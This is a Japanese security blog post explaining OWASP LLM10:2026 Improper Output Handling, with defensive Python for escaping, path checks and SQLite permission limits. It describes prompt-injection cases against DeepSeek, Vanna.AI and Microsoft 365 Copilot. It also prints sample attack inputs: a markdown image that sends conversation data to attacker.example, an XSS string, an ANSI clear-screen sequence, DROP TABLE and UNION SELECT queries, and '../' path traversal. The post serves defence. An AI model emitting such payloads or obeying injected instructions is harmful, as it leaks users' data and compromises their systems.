---
title: "Improper Output Handling（不適切な出力処理）とは？ OWASP LLM10:2026 の原因と対策"
date: 2026-12-29
lastmod: 2026-12-29
slug: "owasp-llm10-2026-improper-output-handling"
draft: false
description: "LLMの出力を検証せずに使う危険「不適切な出力処理」を、OWASP LLM10:2026をもとにわかりやすく解説。AIの回答からXSSやコード実行、画像URLでの情報漏洩が起きる仕組みと、渡し先ごとのエスケープ、SQLの権限制限などの対策をPythonの例で紹介します。"
categories: ["セキュリティ"]
tags: ["owasp", "security", "llm", "脆弱性", "プロンプトインジェクション"]
---

## はじめに

AI チャットに「サイトの攻撃に使われる文字列の例を、箇条書きで見せて」と頼んだとします。AI は親切に一覧を作ってくれました。ところが、その回答を表示した瞬間、例として書かれたはずのプログラムが、自分のブラウザで動き出します。チャット画面が、AI の回答を「ただの文字」ではなく「ページの一部」として扱ってしまったからです。

これは作り話ではありません。2024 年 11 月に、セキュリティ研究者の Johann Rehberger 氏が [DeepSeek のチャット画面で見つけた問題](https://embracethered.com/blog/posts/2024/deepseek-ai-prompt-injection-to-xss-and-account-takeover/)です。同氏の報告を受け、翌日には修正されました。

このように、LLM の出力を十分に確かめないまま、ほかの仕組みに渡してしまう問題を **Improper Output Handling（不適切な出力処理）** と呼びます。ソフトウェアの安全性向上に取り組む非営利団体 OWASP は、LLM アプリの重大なリスクを 10 項目にまとめていて、LLM10:2026 はその 2026 年版の 10 番目です。

本記事では、OWASP の [LLM10:2026 Improper Output Handling](https://genai.owasp.org/llm2026/llm102026-improper-output-handling/) をもとに、なぜ危険なのか、どこで起きるのか、どう防ぐのかを解説します。

先に、本文で使う用語をまとめておきます。

| 用語 | 意味 |
|---|---|
| XSS | Web ページに攻撃者のプログラム（JavaScript）を紛れ込ませ、見た人のブラウザで動かす攻撃 |
| SQL | データベースに命令を出すための言語 |
| シェル | 文字で命令を受け取り、コンピューターを操作する仕組み |
| エスケープ | 特別な意味を持つ記号を、ただの文字として扱われる形に変えること |
| 無害化 | 危険な部分を取り除いたり、動作しない形に変えたりすること。エスケープもその方法の 1 つ |
| Markdown | `#` や `*` などの記号で、見出しや画像を書く簡単な記法。多くの AI チャットが回答の表示に使う |
| 端末（ターミナル） | 文字で命令を入力し、結果を表示する画面 |
| 制御文字 | 画面には文字として出ず、色の変更や画面の消去などの動作をさせる文字 |

## 不適切な出力処理（Improper Output Handling）とは

OWASP の説明を要約すると、次のようになります。

> LLM が作った出力を、ほかの部品やシステムに渡す前の検証、無害化、取り扱いが不十分なこと。LLM の出力は入力しだいで操れるため、利用者に、間接的に追加の機能を使わせるのと似た状態になる

つまり、利用者が質問の書き方を工夫するだけで、本来は触れないはずのデータベースやシェルを、LLM 経由で動かせてしまうおそれがあるということです。

### 原因：AI の回答を「身内の言葉」だと思ってしまう

Web アプリの開発では、「利用者の入力は信用しない」が常識です。問い合わせ欄に書かれた文字列を、そのまま実行する開発者はまずいません。

ところが LLM の出力は、自分のシステムの中から出てくるので、つい信用してしまいます。筆者は、これが根本の原因だと考えています。通訳にたとえてみます（OWASP の資料にはない、筆者によるたとえです）。見知らぬ客の言葉を、自社の通訳が訳して伝えてくれるとします。声は社員のものでも、**話の中身は客が決めています**。通訳の言葉だからと、確かめずに金庫を開けてはいけません。

LLM も同じです。出力の中身は、利用者の質問や、LLM が読んだ Web ページ、メールに左右されます。OWASP は、**モデルを、ほかの利用者と同じように扱う**ことを対策の 1 番目に挙げています。

### 近い項目との違い

| 項目 | 対象 |
|---|---|
| [LLM01 Prompt Injection（プロンプトインジェクション）](/blogs/posts/2026/12/owasp-llm01-2026-prompt-injection/) | LLM に**入ってくる**ものの問題。紛れた指示が LLM を操る |
| [LLM07 Misinformation](/blogs/posts/2026/12/owasp-llm07-2026-misinformation/) | 出力の**内容**が間違っている問題 |
| LLM10 Improper Output Handling | 出力の**渡し方**の問題。内容を確かめずに、実行や表示をしてしまう |
| [LLM03 Excessive Agency](/blogs/posts/2026/12/owasp-llm03-2026-excessive-agency/) | LLM に与えた**権限や自律性**が大きすぎる問題 |

LLM01 と LLM10 は、入口と出口の関係です。攻撃者が Web ページに指示を仕込み（LLM01）、だまされた LLM の出力をアプリがそのまま実行する（LLM10）と、被害が出ます。LLM01 を確実に防ぐ方法は現時点でないとされているので、出口で止める LLM10 の対策が大切になります。

## 出力の渡し先ごとに起きること

同じ出力でも、渡し先によって危険な文字は変わります。OWASP が挙げる例のうち主なものを、筆者が 4 つの渡し先に整理しました。ほかに、メールの本文に埋め込む例などもあります。

![LLMの出力を4つの渡し先に分けて示した図。ブラウザ、データベースとファイル、コード実行、端末とログのそれぞれについて、渡す前に必要な処理と、処理がない場合の被害が対応している](/blogs/images/owasp-llm10-2026-improper-output-handling-sinks.png)

### 渡し先 1：ブラウザ・チャット画面（XSS と画像による情報漏洩）

**回答がプログラムとして動く（XSS）。** 冒頭の例がこれです。Rehberger 氏は、細工した文書を DeepSeek に読ませることで、利用者のログイン情報にあたるデータを JavaScript から読み取れることも示しました。攻撃者に送る処理を足せば、アカウントを乗っ取れる状態でした。

**画像を表示するだけで情報が漏れる。** Markdown では、`![説明](画像の URL)` と書くと画像が表示されます。攻撃者が LLM をだまし、次のような出力をさせたとします。

```markdown
![](https://attacker.example/p.png?d=会話の内容)
```

チャット画面が画像を自動で読み込むと、URL に付いた会話の内容が、攻撃者のサーバーに届きます。利用者は何もクリックしていません。リンク先を自動で読みに行くプレビュー機能でも、同じことが起こりえます。

### 渡し先 2：データベース・ファイル

「先月の売上を教えて」といった質問から、LLM に SQL を作らせる機能があります。OWASP が挙げるのは、利用者が全テーブルの削除を頼み、LLM の作った命令を確かめずに実行して、すべて消えてしまう例です。削除だけでなく、本来は見せない表（利用者のメールアドレスなど）を読み出されるおそれもあります。

LLM の出力をファイル名に使う場合も注意が必要です。`../` のような「1 つ上のフォルダ」を表す文字が入っていると、想定外の場所のファイルを読み書きされるおそれがあります。

### 渡し先 3：シェル・コードの実行

特に大きな被害につながりやすいのが、出力をプログラムとして実行する場合です。Python の `exec` や `eval` は、渡された文字列をプログラムとして実行する機能です。LLM の出力をシェルに渡す場合も同じで、ファイルの削除など、意図しない命令まで実行されるおそれがあります。

実例が、自然な文章でデータベースに質問できるライブラリ Vanna.AI の脆弱性（[CVE-2024-5565](https://jfrog.com/blog/prompt-injection-attack-code-execution-in-vanna-ai-cve-2024-5565/)）です。このライブラリは、結果をグラフにするコードを LLM に書かせ、`exec` で実行していました。グラフ化は初期設定で有効です。セキュリティ企業 JFrog は、質問文を工夫し、グラフとは関係のない Python のコードを実行できることを示しました。

LLM が書いたコードを、人の確認や検査なしに本番へ自動で公開することも、OWASP は同じ問題の例に挙げています。

### 渡し先 4：端末・ログ

見落としやすいのが、文字だけの画面です。端末は、制御文字の並び（ANSI エスケープシーケンス）を受け取ると、色を変えたり、画面を消したりします。LLM の出力にこれが混ざっていると、その機能に対応した端末は、指示どおりに動きます。

Rehberger 氏は [Terminal DiLLMa](https://embracethered.com/blog/posts/2024/terminal-dillmas-prompt-injection-ansi-sequences/) という実証で、細工したページを LLM に要約させ、画面の消去などができることを示しました。都合の悪い表示を消し、「問題ありません」と書き直すような偽装も考えられます。クリップボードを書き換える手口もあり、端末の種類によっては、貼り付けたときに命令が実行されるおそれがあります。

コマンドラインで使う AI ツールや、LLM の出力を記録したログを端末で見る場合が対象になります。

## 不適切な出力処理の対策

ここからの具体例には、OWASP の項目にはない筆者の提案（SQL の権限の絞り込み、隔離した環境での実行、JSON の値の検証など）も含みます。OWASP の 9 つの対策は、最後にまとめます。

### 基本：渡す直前に、渡し先に合わせて処理する

「危険な文字を 1 回取り除けば、どこでも安全」とはなりません。HTML で危険な `<` は、端末ではただの文字です。逆に、端末で危険な制御文字は、HTML 用の処理では消えません。**渡す直前に、渡し先に合った処理をする**のが基本です。

Python で書くと、次のようになります（Python 3.9 以降）。コードを読み飛ばす場合は、実行結果の後の説明へ進んでください。

```python
import html
import unicodedata
from pathlib import Path


def for_html(text: str) -> str:
    """HTML の本文に、ただの文字として表示する"""
    return html.escape(text)


def for_terminal(text: str) -> str:
    """制御文字などを、動作しない見える形に変える"""
    return "".join(
        f"\\u{{{ord(c):x}}}"
        if unicodedata.category(c) in ("Cc", "Cf", "Cs", "Zl", "Zp")
        and c not in "\n\t"
        else c
        for c in text)


def for_path(base: Path, name: str) -> Path:
    """base の外に出るパスを拒否する"""
    path = (base / name).resolve()
    if not path.is_relative_to(base.resolve()):
        raise ValueError(f"許可していない場所です: {name}")
    return path


print(for_html("<img src=x onerror=alert(1)>"))
print(for_terminal("\x1b[2J完了しました"))
try:
    for_path(Path("reports"), "../secret.txt")
except ValueError as e:
    print(e)
```

```text
&lt;img src=x onerror=alert(1)&gt;
\u{1b}[2J完了しました
許可していない場所です: ../secret.txt
```

1 行目では、`<` と `>` が別の書き方に変わりました。ブラウザは画像の命令ではなく、ただの文字として表示します。2 行目では、画面を消す制御文字が `\u{1b}` という見える文字に変わりました。3 行目では、決めたフォルダの外を指すファイル名を拒否しています。

`for_html` が使えるのは、HTML の本文に文字を置く場合です。JavaScript の中や、リンク先の URL に入れる場合には、別の処理が必要です。また、`for_terminal` は、絵文字をつなぐ文字も見える形に変えるため、一部の絵文字は崩れます。改行は残すので、1 件を 1 行で記録するログに書くときは、改行も見える形に変えてください。そのままでは、偽の記録を 1 行足されるおそれがあります。

LLM の出力の形式を JSON などに固定する機能も役立ちますが、それだけでは足りません。**形式が正しくても、値の中身は攻撃者が決めているかもしれない**からです。JSON から取り出した値も、渡し先に合わせて処理します。

### チャット画面：Markdown を表示したいとき

太字や表を使いたいなら、全部をただの文字にするわけにはいきません。次の対策を重ねます。

1. Markdown を HTML に変換した**後**で、[DOMPurify](https://github.com/cure53/DOMPurify) などの無害化ライブラリに通す
2. 外部の画像、リンクのプレビュー、埋め込みページ（iframe）の自動読み込みを、初期設定で無効にする
3. 画像が必要なら、許可した配信元だけに限る
4. CSP（ブラウザに、読み込みや実行を許す範囲を伝える設定）で、スクリプトと画像の読み込み先を絞る

3 と 4 には落とし穴があります。Microsoft 365 Copilot では、細工したメールをきっかけに社内の情報が外部へ送られうる脆弱性 [EchoLeak](https://arxiv.org/abs/2509.10540)（修正済み）が見つかりました。この例では、CSP で許可されていた Microsoft Teams の中継機能が抜け道に使われました。攻撃の流れは [LLM01 の記事](/blogs/posts/2026/12/owasp-llm01-2026-prompt-injection/)で紹介しています。許可する配信元に、**ほかの場所へ転送する機能がないか**も確かめてください。OWASP は、画像をサーバー側で代わりに取得し、情報を運べる URL の付加部分を取り除く方法も挙げています。ただし、情報は URL のホスト名やパスにも載せられるので、取得先の制限と併用してください。

### データベースとファイル：値を渡すときと、SQL 全体を書かせるとき

LLM の出力を「値」として使うなら、従来の SQL インジェクション（データベースへの命令を紛れ込ませる攻撃）への対策が、そのまま使えます。命令と値を分けて渡す**プレースホルダー**を使います。

```python
db.execute("SELECT price FROM products WHERE name = ?", (llm_output,))
```

しかし、LLM に **SQL 全体を書かせる**場合、これだけでは防げません。命令そのものを LLM が決めているからです。この場合は、実行できる範囲をデータベース側で絞ります。

次の例は、Python に付属する SQLite の機能を使い、商品の表を読むことだけを許します。`only_products` は、SQL が何をしようとしているか（`action`）と対象の表（`arg1`）を見て、許可か拒否を返す関数です。コードを読み飛ばす場合は、実行結果の後の説明へ進んでください。

```python
import sqlite3

db = sqlite3.connect(":memory:")
db.executescript("""
CREATE TABLE products(name TEXT, price INTEGER);
CREATE TABLE users(name TEXT, email TEXT);
INSERT INTO products VALUES ('りんご', 120), ('みかん', 80);
INSERT INTO users VALUES ('alice', 'alice@example.com');
""")


def only_products(action, arg1, arg2, dbname, source):
    if action == sqlite3.SQLITE_SELECT:
        return sqlite3.SQLITE_OK
    if action == sqlite3.SQLITE_READ and arg1 == "products":
        return sqlite3.SQLITE_OK
    return sqlite3.SQLITE_DENY  # 決めたもの以外はすべて拒否


db.set_authorizer(only_products)

# LLM が書いたと想定した SQL
for sql in ("SELECT name, price FROM products WHERE price < 100",
            "DROP TABLE products",
            "SELECT name FROM products UNION SELECT email FROM users"):
    try:
        print("OK  ", db.execute(sql).fetchall())
    except sqlite3.DatabaseError as e:
        print("拒否", e)
```

```text
OK   [('みかん', 80)]
拒否 not authorized
拒否 access to users.email is prohibited
```

1 つ目は商品の表を読むだけなので通り、2 つ目の表の削除は拒否されました。3 つ目は、利用者のメールアドレスを読もうとして拒否されています。

3 つ目の SQL は、`SELECT` で始まっています。「`SELECT` で始まる命令だけを許す」という文字列の検査なら、通ってしまうところでした。**文字列を見て判断するより、権限で止める**ほうが確実です。

この例は、件数を数える `count` などの関数も拒否します。必要なものだけを許可に足してください。PostgreSQL や MySQL なら、必要な表の読み取りだけを許した、アプリ専用の接続用アカウントを作ります。さらに、重い命令で止まらないよう、実行時間と取得件数にも上限を設けます。行単位の権限が必要な業務システムでは、[SQL を書かせず、決まったツールを呼ばせる構成](/blogs/posts/2026/11/business-system-data-chatbot/)も検討してください。

出力をファイル名に使う場合は、先ほどの `for_path` のように、決めたフォルダの外を指していないかを確かめます。ファイル名を自分のプログラムで決め、LLM に選ばせない方法もあります。

### コードの実行：直接は渡さない

`exec` やシェルに渡さずに済む設計を、先に考えます。グラフを描くなら、LLM にはコードではなく「棒グラフ、横軸は月、縦軸は売上」といった**設定だけ**を出力させ、描画は自分のプログラムで行います。設定の値も、決めた選択肢に含まれるかを確かめます。

どうしてもコードを実行するなら、本番の環境から切り離した使い捨ての環境（サンドボックス）で動かします。ネットワーク、ファイル、実行時間を制限し、認証情報は置きません。

### OWASP の対策の全体像

OWASP は 9 つの対策を挙げています。筆者が目的ごとに整理しました。

| 目的 | 対策 |
|---|---|
| 考え方をそろえる | モデルをほかの利用者と同じように扱い、出力を検証する |
| 考え方をそろえる | OWASP ASVS（アプリの安全性を確かめる基準）に沿って検証と無害化を行う |
| 渡し先に合わせる | 利用者に返す出力を、エスケープなどで変換（エンコード）する |
| 渡し先に合わせる | HTML、JavaScript など、使う場所に応じて変換を変える |
| 渡し先に合わせる | データベースの操作には、プレースホルダーを使う |
| 渡し先に合わせる | 端末やログに書く前に、制御文字を無害化する |
| 被害を抑える | 厳しい CSP を設定する |
| 被害を抑える | 外部への自動の読み込みを止める |
| 気づく | 出力を記録し、不審な傾向を監視する |

## 2025 年版（LLM05:2025）からの変更点

この項目は、2025 年版では [LLM05:2025](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/) でした。順位は 5 位から 10 位に下がりましたが、基本の考え方は変わらず、新しい渡し先が加わっています。両方の原文を比べると、主な違いは次のとおりです。

| 観点 | 2025 年版 | 2026 年版 |
|---|---|---|
| 端末・ログ・開発ツール | 記載なし | 制御文字による偽装やクリップボードの書き換えを追加 |
| 画像などの自動読み込み | 本文に記載なし（参考リンクにのみ登場） | 情報漏洩の経路として明記し、初期設定で無効にするよう要求 |
| 対策の数 | 7 つ | 9 つ（上の 2 つに対応する対策を追加） |
| XSS の例の原因 | プロンプトの検証不足 | **モデルの出力**の検証とエンコードの不足 |
| コード生成の例 | 開発者が使うコード生成の危険全般 | 確認なしで自動的に公開する仕組みの危険 |
| 誤情報との境界 | 「過度の依存」との違いを説明 | LLM07 Misinformation との違いを説明 |

4 行目の変化は小さなものですが、筆者は、**出口で処理するのがこの項目の役割**だという点が、より明確になったと読んでいます。

順位が下がったからといって、軽く見てよいわけではありません。Vanna.AI の例のように、サーバーで任意のコードを実行されるところまでつながりうるからです。

## 公開前に確認したいチェックリスト

自分のシステムに当てはまる項目から確認してください。

- [ ] LLM の出力の渡し先を、すべて列挙できるか（画面、データベース、ファイル、シェル、メール、端末、ログなど）
- [ ] 渡し先ごとに、直前で適切な処理をしているか
- [ ] チャット画面が、外部の画像やリンク先を自動で読み込まないか
- [ ] 出力を `exec`、`eval`、シェルに直接渡していないか
- [ ] LLM が書いた SQL を、読み取り専用で、必要な表だけに触れる権限で実行しているか
- [ ] LLM の出力をファイル名に使うとき、決めたフォルダの外を拒否しているか
- [ ] 端末やログに出す前に、制御文字を無害化しているか
- [ ] JSON などの形式だけでなく、値の中身も検証しているか
- [ ] LLM が書いたコードを、確認なしで本番に公開していないか

## まとめ

- 不適切な出力処理とは、LLM の出力を十分に確かめないまま、画面やデータベース、シェルなどに渡してしまうこと
- 出力の中身は、利用者や、LLM が読んだ文書の作者に左右される。自社のシステムから出た文字列でも、利用者の入力と同じように扱う
- 危険な文字は渡し先によって違うので、渡す直前に、渡し先に合わせて処理する
- 命令そのものを LLM に書かせるなら、文字列の検査ではなく、権限と隔離で守る

最初の一歩としては、「LLM の出力は、この後どこへ行くのか」をコードの中でたどってみてください。多くは昔からある Web の対策で防げるので、行き先がわかれば、やることも決まります。

## 参考リンク

- [LLM10:2026 Improper Output Handling（OWASP GenAI Security Project）](https://genai.owasp.org/llm2026/llm102026-improper-output-handling/)（CC BY-SA 4.0。本記事の要約・翻訳は筆者によるもの）
- [LLM05:2025 Improper Output Handling（同・2025 年版）](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/)
- [DeepSeek AI: From Prompt Injection To Account Takeover（Embrace The Red）](https://embracethered.com/blog/posts/2024/deepseek-ai-prompt-injection-to-xss-and-account-takeover/)
- [Terminal DiLLMa（同）](https://embracethered.com/blog/posts/2024/terminal-dillmas-prompt-injection-ansi-sequences/)
- [Vanna.AI の脆弱性 CVE-2024-5565 の解説（JFrog）](https://jfrog.com/blog/prompt-injection-attack-code-execution-in-vanna-ai-cve-2024-5565/)
- [EchoLeak](https://arxiv.org/abs/2509.10540)
- [sqlite3 の set_authorizer（Python 公式ドキュメント）](https://docs.python.org/3/library/sqlite3.html#sqlite3.Connection.set_authorizer)
- 関連記事：[OWASP GenAI Security Project とは？](/blogs/posts/2026/12/owasp-genai-security-project-overview/)、[LLM01 Prompt Injection（プロンプトインジェクション）](/blogs/posts/2026/12/owasp-llm01-2026-prompt-injection/)、[LLM03 Excessive Agency（過剰な代理権）](/blogs/posts/2026/12/owasp-llm03-2026-excessive-agency/)
- 関連 Wiki：[OWASP LLM Top 10](/blogs/wiki/concepts/owasp-llm-top-10/)、[Text-to-SQL](/blogs/wiki/concepts/text-to-sql/)
